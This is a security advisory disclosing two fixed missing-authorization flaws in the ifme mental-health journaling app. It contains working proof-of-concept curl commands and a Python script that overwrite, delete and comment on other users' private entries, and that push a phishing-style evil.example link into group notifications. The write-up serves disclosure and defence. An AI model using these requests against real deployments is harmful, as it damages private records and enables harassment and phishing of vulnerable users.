https://github.com/ifmeorg/ifme

## Finding 1: Moment and Strategy update and destroy actions perform no ownership check, letting any user overwrite or delete any other user's private record

## Disclosure

 - 23 Nov 2026 - reported through a GitHub private security advisory https://github.com/ifmeorg/ifme/security/advisories/GHSA-f5hr-9446-86gj
 - 30 Dec 2026 - fixed on `main` in commit [db8cce8](https://github.com/ifmeorg/ifme/commit/db8cce8dae) ([#2588](https://github.com/ifmeorg/ifme/pull/2588), "Enforce ownership on update/destroy actions"), released in v10.10.2. The pull request credits a different reporter.
 - 30 Dec 2026 - advisory closed by the maintainer with the comment "Already fixed!", not published, no CVE
 - 30 Dec 2026 - disclosed

<img width="1166" height="1068" alt="image" src="https://github.com/user-attachments/assets/2f00490d-f17d-40e3-a66a-749525fff165" />


### Version

Tested on v10.5.8 (commit `a9fccea784d68ad71d9342c6ebc36773fd88f1bf`). Fixed in v10.10.2.

## Summary

`MomentsController#update`, `MomentsController#destroy`, `StrategiesController#update` and `StrategiesController#destroy` perform no ownership or viewer check on the target record before changing or deleting it. The record is looked up only by its slug (`Moment.friendly.find(params[:id])` / `Strategy.friendly.find(params[:id])`) in a `before_action`, and the update and destroy path (`Shared#shared_update`, `Shared#shared_destroy`) then operates on that record directly. Any signed-in user who knows or guesses another user's record slug can rewrite its content or permanently delete it, even though the same app blocks that user from viewing the record.

ifme is a mental-health journaling app. Moments are personal journal entries and Strategies are personal coping strategies. The privacy model is "only you, unless you add a specific ally or group as a viewer". The read path enforces that model; the write and delete paths do not.

## Details

`app/controllers/moments_controller.rb`:

```ruby
before_action :set_moment, only: %i[show edit update destroy picture acknowledge_crisis_prevention]
...
def update
  ...
  shared_update(@moment, moment_params)
end

def destroy
  @moment.destroy
  redirect_to_path(moments_path)
end
...
def set_moment
  @moment = Moment.friendly.find(params[:id])
rescue ActiveRecord::RecordNotFound
  redirect_to_path(moments_path)
end
```

`edit` redirects non-owners (`redirect_to_path(moment_path(@moment)) unless @moment.user_id == current_user.id`), but `update` and `destroy` do not repeat that check, and `set_moment` does not scope the lookup to the current user.

`app/controllers/concerns/shared.rb`:

```ruby
def shared_update(model_object, model_params)
  action = model_object.update(model_params)
  create_or_update(action, model_object, true)
end

def shared_destroy(model_object)
  remove_model_objects(model_object)
  model_object.destroy
  redirect_to_path(index_path(model_object))
end
```

There is no ownership check anywhere in this path. `StrategiesController` uses the same `Shared` module and the same lookup pattern.

Read access to the same records is scoped, in `app/helpers/comments_helper.rb`:

```ruby
def show_with_comments(subject)
  model_name = subject.class.name.downcase
  if current_user.id != subject.user_id && hide_page?(subject)
    return redirect_to_path(send("#{model_name.pluralize}_path"))
  end
  ...
end

def hide_page?(subject)
  (!current_user.mutual_allies?(subject.user) && !subject.viewer?(current_user)) \
  || !subject.published?
end
```

The app has no authorization library (Pundit, CanCanCan), no model-level ownership callback and no app-wide authorization `before_action` beyond sign-in.

## Steps To Reproduce

Two confirmed, unrelated accounts with no ally or group relationship. `jar_a.txt` and `jar_b.txt` hold each user's session cookie; `$TOKEN_A` and `$TOKEN_B` are each user's CSRF token.

```
# User A creates a private Moment (default "Only you" visibility, no viewers)
curl -s -c jar_a.txt -b jar_a.txt http://TARGET/moments \
  --data-urlencode "authenticity_token=$TOKEN_A" \
  --data-urlencode "moment[name]=My Private Journal Entry" \
  --data-urlencode "moment[why]=example private note" \
  --data-urlencode "moment[fix]=example coping plan" \
  --data-urlencode "moment[comment]=0" \
  --data-urlencode "moment[bookmarked]=0" \
  --data-urlencode "publishing=1"
# -> 302, record created at /moments/my-private-journal-entry

# Control: User B tries to view it and is blocked
curl -s -b jar_b.txt -o /dev/null -w "%{http_code} %{redirect_url}\n" \
  http://TARGET/moments/my-private-journal-entry
# -> 302 http://TARGET/moments

# Exploit: User B sends a PATCH to the same record
curl -s -b jar_b.txt -X PATCH http://TARGET/moments/my-private-journal-entry \
  --data-urlencode "authenticity_token=$TOKEN_B" \
  --data-urlencode "_method=patch" \
  --data-urlencode "moment[name]=TAMPERED BY USER B" \
  --data-urlencode "moment[why]=overwritten cross-user content" \
  --data-urlencode "moment[fix]=overwritten" \
  --data-urlencode "moment[comment]=0" \
  --data-urlencode "moment[bookmarked]=0" \
  --data-urlencode "publishing=1"
# -> 302

# User A's list now shows B's content on A's record
curl -s -b jar_a.txt http://TARGET/moments.json
# -> {"data":[{"name":"TAMPERED BY USER B", ... "storyBy":{"author":"...User A..."}}]}
```

Delete, on a second Moment owned by A and created the same way at `/moments/second-private-entry`:

```
curl -s -b jar_b.txt -X DELETE http://TARGET/moments/second-private-entry \
  --data-urlencode "authenticity_token=$TOKEN_B" \
  --data-urlencode "_method=delete"
# -> 302

curl -s -b jar_a.txt http://TARGET/moments.json
# -> the second entry is gone from User A's list
```

The same steps on a Strategy: User A created a private Strategy at `/strategies/my-coping-strategy`, the control GET by User B was redirected to `/strategies`, the PATCH by User B returned 302, and User A's `GET /strategies.json` showed the record renamed to "TAMPERED STRATEGY BY B" while still attributed to User A.

A second, independent run with new accounts and new records reproduced the control and the exploit for both Moment and Strategy.

## Impact

Any authenticated user, with no relationship to another user (no mutual ally, no group membership, no viewer grant), can overwrite the full content of, or permanently delete, that user's private Moment (a personal mental-health journal entry) or Strategy (a personal coping strategy) using only the record's slug. Reading another user's private content is not possible through this path.

## Suggested fix

Add an ownership check at the top of the update and destroy actions on both controllers, as `edit` already does, or scope the record lookups to `current_user.moments` / `current_user.strategies` for these actions and return not found for another user's record. Commit db8cce8 adds a `redirect_unless_owner_for` helper for update and destroy on moments, strategies, categories, moods and medications.

## CWE

CWE-862: Missing Authorization

## CVSS

8.0 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H)

## Finding 2: CommentsController#create never checks that the caller may see the Moment, Strategy or Meeting being commented on

## Disclosure

 - 16 Nov 2026 - reported through a GitHub private security advisory https://github.com/ifmeorg/ifme/security/advisories/GHSA-g9jg-9jw9-c2x8
 - 30 Dec 2026 - advisory closed by the maintainer at 06:08 UTC with the comment "Already resolved!", not published, no CVE
 - 30 Dec 2026 - fixed on `main` at 06:14 UTC in commit [a8d4698](https://github.com/ifmeorg/ifme/commit/a8d4698638) ([#2590](https://github.com/ifmeorg/ifme/pull/2590), "Add authorization check to comment creation"), released in v10.10.4
 - 30 Dec 2026 - disclosed

<img width="1026" height="986" alt="image" src="https://github.com/user-attachments/assets/5a9611ac-f90c-4164-bf8c-a1751b480147" />

### Version

Tested on commit `a9fccea784d68ad71d9342c6ebc36773fd88f1bf` (v10.5.8). Fixed in v10.10.4.

## Summary

`POST /comments/create` takes `comment[commentable_type]` and `comment[commentable_id]` from the request and stores a comment on that record. No code compares the caller with the record's owner, its `viewers` list, its mutual allies, or the meeting's group. Any signed-in account can therefore attach comments to another user's private Moment, including journal entries shared with nobody, and to a Meeting of a group it does not belong to. Posting to a Meeting also creates a notification row and runs the notification mailer for every member of that meeting, with the attacker's text. The read path for the same records is guarded; the write path is not.

## Details

The read path is gated. `MomentsController#show` calls `show_with_comments`, which redirects anyone who is not the owner, a listed viewer or a mutual ally:

```ruby
def hide_page?(subject)
  (!current_user.mutual_allies?(subject.user) \
  && !subject.viewer?(current_user)) \
  || !subject.published?
end
```

`MeetingsController#show` redirects users who are not members of the meeting's group.

The write path has no such gate (`app/controllers/comments_controller.rb`):

```ruby
def create
  response = {
    comment: generate_comments(
      Comment.where(id: handle_create(params[:comment]))
    ).first
  }
  render json: response, status: :ok
...
def handle_create(comment_params)
  comment = Comment.create_from!(
    comment_params.merge(comment_by: current_user.id)
  )
  comment.notify_of_creation!(current_user)
  comment.id
end
```

`Comment.create_from!` (`app/models/comment.rb`) only validates that `commentable_type` is one of `Moment Strategy Meeting` and that the text is present, then calls `Comment.create!` with the supplied `commentable_id`. It does not load the commentable, so a nonexistent id is stored too (the later `notify_of_creation!` raises and the request returns 500 after the row is saved).

For a Meeting, `notify_of_creation!` goes to `handle_meeting`, which creates a `Notification` for every `MeetingMember` other than the commenter and calls `NotificationMailer.notification_email` for each.

The Moment owner sees the injected comment, because `CommentViewersService#viewable?` is true for the commentable owner regardless of who wrote the comment.

## Steps To Reproduce

Setup: users alice (owns Moment id 1, slug `alice-private-journal`, `viewers` empty), mallory (no relationship to anyone), bob and leader (members of Group 1 and its Meeting 1, slug `leaders-meeting`). Script:

```python
import re, requests
B = 'http://TARGET'
PW = '<password>'
def login(name):
    s = requests.Session()
    r = s.get(B + '/users/sign_in')
    t = re.search(r'name="authenticity_token" value="([^"]+)"', r.text).group(1)
    r = s.post(B + '/users/sign_in', data={'authenticity_token': t, 'user[email]': name + '@lab.test', 'user[password]': PW}, allow_redirects=False)
    assert r.status_code == 302 and 'sign_in' not in r.headers['Location']
    r = s.get(B + '/moments/new')
    s.csrf = re.search(r'name="csrf-token" content="([^"]+)"', r.text).group(1)
    return s
def comment(s, ctype, cid, text, vis='all'):
    return s.post(B + '/comments/create', headers={'X-CSRF-Token': s.csrf, 'Accept': 'application/json'},
                  data={'comment[commentable_type]': ctype, 'comment[commentable_id]': cid, 'comment[comment]': text, 'comment[visibility]': vis})
mal, alice, bob = login('mallory'), login('alice'), login('bob')
print(mal.get(B + '/moments/alice-private-journal', allow_redirects=False).status_code)            # control
print(mal.get(B + '/meetings/leaders-meeting', allow_redirects=False).status_code)                  # control
print(comment(mal, 'Moment', 1, 'MALLORY-INJECTED-ON-PRIVATE-MOMENT').status_code)
r = alice.get(B + '/moments/alice-private-journal'); print(r.status_code, 'MALLORY-INJECTED-ON-PRIVATE-MOMENT' in r.text)
print(comment(mal, 'Meeting', 1, 'MALLORY-NOTIF-TEST: click http://evil.example/x').status_code)
```

Output (abbreviated):

```
--- control: mallory GET alice private moment page
302 http://TARGET/moments
--- control: mallory GET meeting page (not in the group)
302 http://TARGET/groups
--- exploit 1: mallory POST comment on alice private moment id=1
200 {"comment":{"commentByName":"mallory","comment":"MALLORY-INJECTED-ON-PRIVATE-MOMENT", ...
--- owner alice views her moment
200 True
--- exploit 2: mallory POST comment on meeting id=1 of a group she is not in
200 {"comment":{"commentByName":"mallory", ...
```

Database state afterwards (`select ... from notifications`), one row per meeting member for the outsider's comment:

```
 id | user_id |       uniqueid       | data
  4 |       4 | comment_on_Meeting_5 | {"user":"mallory","user_id":2,"commentid":5,"comment":"MALLORY-NOTIF-TEST: click http://evil.example/x",...,"typename":"Leaders Meeting"}
  5 |       3 | comment_on_Meeting_5 | {"user":"mallory", ... same comment ...}
```

user_id 3 is bob and 4 is leader, the two members of Meeting 1. The Rails log shows `NotificationMailer#notification_email: processed outbound mail` for the call.

Nonexistent record: `comment(mal, 'Moment', 9999, 'x')` returns 500, but `select * from comments` shows the row with `commentable_id` 9999 was inserted.

A second, independent run on a new draft Moment with the owner's comments setting off (`comment=0`) also accepted and saved a stranger's comment.

## Impact

Any registered user can (a) write a comment onto another user's private Moment that the owner then sees on their own page under the attacker's name, with no relationship to the owner; (b) post text into a Meeting of a closed group and have a notification row created and the mailer run for each member of that meeting, with attacker-chosen text including links; (c) write rows for nonexistent records. In a peer-support product built around private journal entries and closed groups, unsolicited content on a private entry and notifications into closed groups is a harassment and phishing vector. No private data is read through this path.

## Suggested fix

In `CommentsController#create`, load the commentable and refuse unless the current user passes the same check the show actions use (owner, `viewer?`, mutual ally and published for Moment and Strategy; `member?` for Meeting), returning 404 otherwise. Validate that the commentable exists in `Comment.create_from!`. Commit a8d4698 adds a `CommentableAuthorizationService` that applies these checks.

## CWE

CWE-862: Missing Authorization; CWE-639: Authorization Bypass Through User-Controlled Key

## CVSS

4.3 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N)
